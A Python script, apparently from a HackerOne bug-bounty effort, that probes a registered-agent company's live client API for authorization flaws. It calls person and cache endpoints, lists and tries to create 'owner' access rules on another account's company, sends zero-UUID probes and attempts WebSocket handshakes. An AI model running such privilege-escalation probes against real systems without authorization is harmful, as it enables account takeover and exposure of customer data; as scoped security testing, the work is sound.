#!/usr/bin/env python3
"""SAQR session4 battery 3: NWRA permission-model & misc-endpoint battery.

Targets: companies/:id/access_rules CRUD (privilege model), account_cache/:key,
ephemeral_messages, connection_info, person embeds, ActionCable WS handshake.
Own pair a@/b@ only + one structural zero-uuid probe per handler (scope-guard).
"""
import json
import socket
import base64
import os
import sys
import time
from pathlib import Path

import requests

sys.path.insert(0, "/home/z/my-project/saqr-ai/scripts")
import nwra_mint  # noqa: E402

HANDLE = "xxssrf"
BASE = "https://accounts.northwestregisteredagent.com/api/v3/client"
OUT = Path("/home/z/my-project/saqr-ai/runs/corporatetools/battery3-permissions.json")
H = {
    "X-HackerOne-Handle": HANDLE,
    "User-Agent": "SAQR-AI permission battery (handle:xxssrf)",
    "Accept": "application/vnd.api+json, application/json;q=0.9",
    "Origin": "https://accounts.northwestregisteredagent.com",
}
ZERO = "00000000-0000-0000-0000-000000000000"


def tok(label):
    res = nwra_mint.mint(label, f"secrets/nwra-{label}-cookies.json")
    if not res.get("ok"):
        raise SystemExit(f"mint failed {label}: {res}")
    return open(f"/tmp/{label}-nw-tok.txt").read().strip()


def api(method, path, token, body=None, label="", note=""):
    url = path if path.startswith("http") else BASE + path
    r = requests.request(
        method, url,
        headers={**H, "Authorization": f"Bearer {token}",
                 "Content-Type": "application/json"},
        json=body, timeout=25,
    )
    rec = {"actor": label, "method": method,
           "path": url.replace(BASE, "").split("?")[0],
           "status": r.status_code, "len": len(r.content),
           "body": r.text[:420]}
    if note:
        rec["note"] = note
    return rec, r


def ws_probe(host, path, token, tag):
    """Minimal ActionCable handshake attempt; returns status or error."""
    try:
        s = socket.create_connection((host, 443), timeout=10)
        import ssl
        ss = ssl.create_default_context().wrap_socket(s, server_hostname=host)
        key = base64.b64encode(os.urandom(16)).decode()
        req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
               f"Upgrade: websocket\r\nConnection: Upgrade\r\n"
               f"Sec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n"
               f"Origin: https://accounts.northwestregisteredagent.com\r\n"
               f"Authorization: Bearer {token[:20]}...\r\n\r\n")
        ss.send(req.encode())
        resp = ss.recv(400).decode("utf-8", "ignore")
        ss.close()
        return {"tag": tag, "response_head": resp.split("\r\n\r\n")[0][:200]}
    except Exception as e:
        return {"tag": tag, "error": str(e)[:150]}


def main():
    ta, tb = tok("a"), tok("b")
    tests = []

    # 0) own person detail (check embedded PII), connection_info, misc
    rec, r = api("GET", "/person", ta, label="a", note="person-detail")
    tests.append(rec)
    person_a = None
    try:
        person_a = r.json().get("result") or r.json().get("data")
    except Exception:
        pass
    rec2, r2 = api("GET", "/person", tb, label="b", note="person-detail")
    tests.append(rec2)

    for p, who in (("/connection_info", "a"), ("/ephemeral_messages", "a"),
                   ("/account_cache/test-key", "a"),
                   ("/faq_categories/categories_with_pages", "a"),
                   ("/registered_agents/our_addresses", "a")):
        rec, _ = api("GET", p, ta, label=who, note="misc")
        tests.append(rec)

    # 1) access_rules model
    # b@ owns company 9d18b50f; a@ is sharee. a@ has NO company of its own.
    BCO = "9d18b50f-9987-402f-b5f2-1d7c5afe4072"
    # a@ (sharee) lists access rules on b@'s company
    rec, _ = api("GET", f"/companies/{BCO}/access_rules", ta, label="a",
                 note="sharee-lists-rules")
    tests.append(rec)
    # b@ (owner) lists own
    rec, _ = api("GET", f"/companies/{BCO}/access_rules", tb, label="b",
                 note="owner-lists-rules")
    tests.append(rec)
    # structural zero-uuid probe (handler reach)
    rec, _ = api("GET", f"/companies/{ZERO}/access_rules", ta, label="a",
                 note="structural-zero-uuid")
    tests.append(rec)
    # cross write: a@ tries to create a rule on b@'s company (escalation)
    rec, _ = api("POST", f"/companies/{BCO}/access_rules", ta,
                 body={"access_rule": {"role": "owner", "email": "a@tolvix.xyz"}},
                 label="a", note="sharee-creates-rule-escalation")
    tests.append(rec)
    # structural write on zero uuid
    rec, _ = api("POST", f"/companies/{ZERO}/access_rules", ta,
                 body={"access_rule": {"role": "owner", "email": "a@tolvix.xyz"}},
                 label="a", note="structural-zero-write")
    tests.append(rec)

    # 2) WS handshake (ActionCable) with and without auth
    ws1 = ws_probe("accounts.northwestregisteredagent.com",
                   "/api/v3/cable", ta, "ws-v3cable-auth")
    tests.append(ws1)
    ws2 = ws_probe("accounts.northwestregisteredagent.com",
                   "/cable", ta, "ws-root-cable")
    tests.append(ws2)
    ws3 = ws_probe("accounts.northwestregisteredagent.com",
                   "/api/v3/cable", "", "ws-v3cable-noauth")
    tests.append(ws3)

    out = {
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "handle": HANDLE,
        "tests": tests,
    }
    OUT.write_text(json.dumps(out, indent=1))
    for t in tests:
        head = t.get("status", "?")
        print(f"{t.get('note','?'):38} {t.get('actor','-'):2} {t.get('method','')} "
              f"{t.get('path','-')[:60]:60} -> {head}")


if __name__ == "__main__":
    main()
